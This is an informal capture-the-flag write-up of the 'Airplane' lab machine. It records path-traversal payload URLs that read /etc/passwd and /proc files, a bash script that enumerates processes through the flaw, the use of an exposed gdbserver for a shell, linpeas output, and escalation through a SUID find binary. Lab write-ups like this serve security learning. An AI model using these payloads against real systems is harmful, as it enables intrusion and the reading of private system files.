

# nmap
22,6048,8000



# dirb, dirbuster, ffuf
nothing

# port 8000
Werkzeug/3.0.2 Python/3.8.10

http://airplane.thm:8000/?page=../../../../../../../../../../../../../../..//etc//passwd
this reutrn /etc/password file as lfi.


next let's check other imp files:
and read /proc/self/environ

and running as hudson.
```
HOME=/home/hudson
USER=hudson
LOGNAME=hudson
SHELL=/bin/bash
```

then from /proc/self/cgroup found `/etc/systemd/system/python-webapp.service`


and then from that file got
```sh
[Unit]
Description=Airplane WebApp
After=network.target

[Service]
ExecStart=/usr/bin/python3 app.py
WorkingDirectory=/home/hudson/app/
Restart=always
User=hudson

[Install]
WantedBy=multi-user.target
```


http://airplane.thm:8000/?page=../../../../../../../../../../../..//home/hudson/app/static/index.html
http://airplane.thm:8000/?page=../../../../../../../../../../../..//home/hudson/app/templates/airplane.html

next check process with script 

```sh
#!/bin/bash

BASE_URL="http://airplane.thm:8000/?page="

for pid in $(seq 1 5000); do

    TARGET="../../../..//proc/$pid/status"

    RESP=$(curl -s --max-time 1 "${BASE_URL}${TARGET}")

    if echo "$RESP" | grep -q "Name:"; then
        NAME=$(echo "$RESP" | grep "Name:" | head -n1 | awk '{print $2}')
        STATE=$(echo "$RESP" | grep "State:" | head -n1 | cut -d':' -f2)

        echo "[+] PID $pid -> $NAME $STATE"
    fi

done
```

and 
```
[+] PID 531 -> gdbserver 	S (sleeping)
[+] PID 533 -> python3 	S (sleeping)
[+] PID 540 -> unattended-upgr 	S (sleeping)
[+] PID 541 -> gmain 	S (sleeping)
[+] PID 542 -> probing-thread 	S (sleeping)
[+] PID 551 -> cleanup 	S (sleeping)
[+] PID 557 -> gdbus 	S (sleeping)
[+] PID 558 -> sshd 	S (sleeping)
[+] PID 559 -> amazon-ssm-agen 	S (sleeping)
[+] PID 562 -> whoopsie 	S (sleeping)
[+] PID 565 -> kerneloops 	S (sleeping)
[+] PID 567 -> kerneloops 	S (sleeping)
[+] PID 568 -> gmain 	S (sleeping)
[+] PID 569 -> gdbus 	S (sleeping)
[+] PID 573 -> airplane 	t (tracing stop)
```

This suggest:

🧠 A debugger is attached to the application OR a debugging workflow is active.


and

```
$curl -s "http://airplane.thm:8000/?page=../../../..//proc/531/cmdline" | tr '\0' ' '
/usr/bin/gdbserver 0.0.0.0:6048 airplane 
```

and https://www.exploit-db.com/exploits/50539

with this was able to get user hudson.
![1](hudson.png)

after adding ssk public key to authorized_keys file was able to ssh into it.
as hudson checked process but no luck. then start chekcing files.

```
./.local/share/keyrings:
total 16
4 drwx------  2 hudson hudson 4096 Nis 17  2024 .
4 drwx------ 15 hudson hudson 4096 Nis 17  2024 ..
4 -rw-------  1 hudson hudson  105 Nis 17  2024 login.keyring
4 -rw-------  1 hudson hudson  207 Nis 17  2024 user.keystore

./.local/share/gvfs-metadata:
total 116
 4 drwx------  2 hudson hudson  4096 Nis 17  2024 .
 4 drwx------ 15 hudson hudson  4096 Nis 17  2024 ..
 4 -rw-------  1 hudson hudson   108 Nis 17  2024 home
32 -rw-rw-r--  1 hudson hudson 32768 Nis 17  2024 home-581caa8f.log
 4 -rw-------  1 hudson hudson    64 Nis 17  2024 root
32 -rw-rw-r--  1 hudson hudson 32768 Nis 17  2024 root-686aae7d.log
 4 -rw-------  1 hudson hudson   108 Nis 17  2024 trash:
32 -rw-rw-r--  1 hudson hudson 32768 Nis 17  2024 trash:-eb7d7dc4.lo

./.local/share/evolution/tasks/system:
total 12
4 drwx------ 2 hudson hudson 4096 Nis 17  2024 .
4 drwxrwxr-x 4 hudson hudson 4096 Nis 17  2024 ..
4 -rw-rw-r-- 1 hudson hudson  173 Nis 17  2024 tasks.ics


./.local/share/evolution/addressbook/system:
total 96
 4 drwx------ 3 hudson hudson  4096 Nis 17  2024 .
 4 drwxrwxr-x 4 hudson hudson  4096 Nis 17  2024 ..
84 -rw-r--r-- 1 hudson hudson 86016 Nis 17  2024 contacts.db


/.config/pulse:
total 44
 4 drwx------  2 hudson hudson  4096 Nis 17  2024 .
 4 drwx------ 11 hudson hudson  4096 Nis 17  2024 ..
 4 -rw-------  1 hudson hudson   696 Nis 17  2024 60872fcfad274287949fedbba5cecd0a-card-database.tdb
 4 -rw-------  1 hudson hudson     1 Haz 25 13:29 60872fcfad274287949fedbba5cecd0a-default-sink
 4 -rw-------  1 hudson hudson     1 Haz 25 13:29 60872fcfad274287949fedbba5cecd0a-default-source
 8 -rw-------  1 hudson hudson  8192 Nis 17  2024 60872fcfad274287949fedbba5cecd0a-device-volumes.tdb
12 -rw-------  1 hudson hudson 12288 Nis 17  2024 60872fcfad274287949fedbba5cecd0a-stream-volumes.tdb
 4 -rw-------  1 hudson hudson   256 Nis 17  2024 cookie



/.config/dconf:
total 12
4 drwx------  2 hudson hudson 4096 Nis 17  2024 .
4 drwx------ 11 hudson hudson 4096 Nis 17  2024 ..
4 -rw-rw-r--  1 hudson hudson 1666 Nis 17  2024 user



./.cache/tracker:
total 4000
   4 drwxr-xr-x  2 hudson hudson    4096 Nis 17  2024 .
   4 drwx------ 11 hudson hudson    4096 Haz 25 13:29 ..
   4 -rw-rw-r--  1 hudson hudson      11 Nis 17  2024 db-locale.txt
   4 -rw-rw-r--  1 hudson hudson       2 Nis 17  2024 db-version.txt
   4 -rw-rw-r--  1 hudson hudson       5 Nis 17  2024 first-index.txt
   4 -rw-rw-r--  1 hudson hudson      10 Nis 17  2024 last-crawl.txt
   4 -rw-rw-r--  1 hudson hudson      11 Nis 17  2024 locale-for-miner-apps.txt
3608 -rw-r--r--  1 hudson hudson 3694592 Nis 17  2024 meta.db
   4 -rw-rw-r--  1 hudson hudson       5 Nis 17  2024 no-need-mtime-check.txt
 356 -rw-rw-r--  1 hudson hudson  363086 Nis 17  2024 ontologies.gvdb
   4 -rw-rw-r--  1 hudson hudson       1 Nis 17  2024 parser-version.txt

./.cache/ubuntu-report:
total 12
4 drwx------  2 hudson hudson 4096 Nis 17  2024 .
4 drwx------ 11 hudson hudson 4096 Haz 25 13:29 ..
4 -rw-rw-r--  1 hudson hudson   16 Nis 17  2024 pending

./.cache/update-manager-core:
total 16
4 drwxrwxr-x  2 hudson hudson 4096 Nis 17  2024 .
4 drwx------ 11 hudson hudson 4096 Haz 25 13:29 ..
8 -rw-rw-r--  1 hudson hudson 5623 Nis 17  2024 meta-release-lts

./.config:
total 60
4 drwx------ 11 hudson hudson 4096 Nis 17  2024 .
4 drwxr-xr-x 16 hudson hudson 4096 Nis 17  2024 ..
4 drwx------  2 hudson hudson 4096 Nis 17  2024 dconf
4 drwx------  3 hudson hudson 4096 Nis 17  2024 evolution
4 -rw-rw-r--  1 hudson hudson    3 Nis 17  2024 gnome-initial-setup-done
4 drwx------  3 hudson hudson 4096 Nis 17  2024 gnome-session
4 drwxr-xr-x  2 hudson hudson 4096 Nis 17  2024 goa-1.0
4 drwx------  2 hudson hudson 4096 Nis 17  2024 gtk-3.0
4 drwx------  3 hudson hudson 4096 Nis 17  2024 ibus
4 -rw-rw-r--  1 hudson hudson  559 Nis 17  2024 monitors.xml
4 drwxr-xr-x  2 hudson hudson 4096 Nis 17  2024 nautilus
4 drwx------  2 hudson hudson 4096 Nis 17  2024 pulse
4 drwx------  2 hudson hudson 4096 Nis 17  2024 update-notifier
4 -rw-------  1 hudson hudson  633 Nis 17  2024 user-dirs.dirs
4 -rw-rw-r--  1 hudson hudson    5 Nis 17  2024 user-dirs.locale
```

### linpeas.sh
when found nothing in those files,

and found

```sh
╔══════════╣ Sudo version
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#sudo-version
Sudo version 1.8.31

Vulnerable to CVE-2021-3560


╔══════════╣ Systemd Information
╚ https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html#systemd-path---relative-paths
═╣ Systemd version and vulnerabilities? .............. 245.4
3.23
═╣ Services running as root? ..... 
═╣ Running services with dangerous capabilities? ... 
═╣ Services with writable paths? . acpid.service: Uses relative path '$OPTIONS' (from ExecStart=/usr/sbin/acpid $OPTIONS)
gdbserver-airplane.service: Uses relative path '0.0.0.0:6048' (from ExecStart=/usr/bin/gdbserver 0.0.0.0:6048 airplane)
kerneloops.service: Uses relative path '$DAEMON_ARGS' (from ExecStart=/usr/sbin/kerneloops $DAEMON_ARGS)
networkd-dispatcher.service: Uses relative path '$networkd_dispatcher_args' (from ExecStart=/usr/bin/networkd-dispatcher $networkd_dispatcher_args)
python-webapp.service: Uses relative path 'app.py' (from ExecStart=/usr/bin/python3 app.py)
rsyslog.service: Uses relative path '-n' (from ExecStart=/usr/sbin/rsyslogd -n -iNONE)


══╣ Polkit Binary
Pkexec binary found at: /usr/bin/pkexec
Pkexec binary has SUID bit set!
-rwsr-xr-x 1 root root 31032 Şub 21  2022 /usr/bin/pkexec
pkexec version 0.105




-rwsr-xr-x 1 carlos carlos 313K Şub 18  2020 /usr/bin/find


═════════╣ Syslog configuration (limit 50)



module(load="imuxsock") # provides support for local system logging



module(load="imklog" permitnonkernelfacility="on")


$ActionFileDefaultTemplate RSYSLOG_TraditionalFileFormat

$RepeatedMsgReduction on

$FileOwner syslog
$FileGroup adm
$FileCreateMode 0640
$DirCreateMode 0755
$Umask 0022
$PrivDropToUser syslog
$PrivDropToGroup syslog

$WorkDirectory /var/spool/rsyslog

$IncludeConfig /etc/rsyslog.d/*.conf
╔══════════╣ Auditd configuration (limit 50)
auditd configuration Not Found
╔══════════╣ Log files with potentially weak perms (limit 50)
   919756     40 -rw-r-----   1 syslog   adm         35186 Haz 25 12:38 /var/log/auth.log.1
   917979     16 -rw-r--r--   1 root     adm         13518 Nis 17  2024 /var/log/dmesg.4.gz
   921490      4 -rw-r-----   1 root     adm           461 Nis 17  2024 /var/log/apport.log.1
   917931    312 -rw-------   1 syslog   adm        319477 Nis 17  2024 /var/log/installer/syslog
   919826      8 -rw-r-----   1 syslog   adm          7386 Haz 25 15:02 /var/log/auth.log
   919083      4 -rw-r-----   1 root     adm          3670 Haz 25 13:21 /var/log/apt/term.log
   919111     20 -rw-r-----   1 root     adm         18874 Nis 17  2024 /var/log/apt/term.log.1.gz
   919757     12 -rw-r-----   1 root     adm         10908 Nis 18  2024 /var/log/cups/access_log.1
   919734      4 -rw-r-----   1 root     adm           540 Haz 25 14:35 /var/log/cups/access_log
   917991     16 -rw-r--r--   1 root     adm         13581 Nis 17  2024 /var/log/dmesg.1.gz
   917994     44 -rw-r--r--   1 root     adm         43849 Haz 25 12:38 /var/log/dmesg
   919784      4 -rw-r-----   1 syslog   adm          2841 Haz 25 13:21 /var/log/kern.log
   918481     16 -rw-r--r--   1 root     adm         13503 Nis 17  2024 /var/log/dmesg.2.gz
   919774    192 -rw-r-----   1 syslog   adm        196065 Haz 25 15:02 /var/log/syslog
   918440     44 -rw-r--r--   1 root     adm         44463 Nis 18  2024 /var/log/dmesg.0
   919082      0 -rw-r-----   1 root     adm             0 Haz 25 12:38 /var/log/apport.log
   919741   2288 -rw-r-----   1 syslog   adm       2334754 Haz 25 12:38 /var/log/syslog.1
   919754    560 -rw-r-----   1 syslog   adm               565674 Haz 25 12:38 /var/log/kern.log.1
   917708     16 -rw-r--r--   1 root     adm                13430 Nis 17  2024 /var/log/dmesg.3.gz





```

## user: carlos
using find binary with suid was able to get user carlos.
![2](carlos.png)


and found nothing but was ablw to get permission as carlos but not carlos user.
so run linpeas.sh again.

and again use find to add key as nothing i was able to found.
![3](carlos1.png)



## root

and after many search i thought of using fi.
and was able to get root
![4](root.png)





